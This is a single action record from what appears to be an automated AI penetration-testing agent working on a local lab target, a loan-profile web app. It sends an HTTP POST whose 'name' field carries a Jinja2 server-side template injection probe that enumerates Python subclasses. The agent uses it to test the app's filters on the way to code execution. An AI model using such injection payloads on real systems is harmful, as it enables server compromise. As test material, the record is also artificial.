# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证直接访问subclasses()是否触发500，区分调用与长度过滤器的差异

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示subclasses()可安全调用，500表示被拦截或过滤器链异常","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if self.__class__.__mro__[1].__subclasses__() %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证直接访问subclasses()是否触发500，区分调用与长度过滤器的差异","identifier":"test_subclasses_direct_access","next_movements":[]}
```

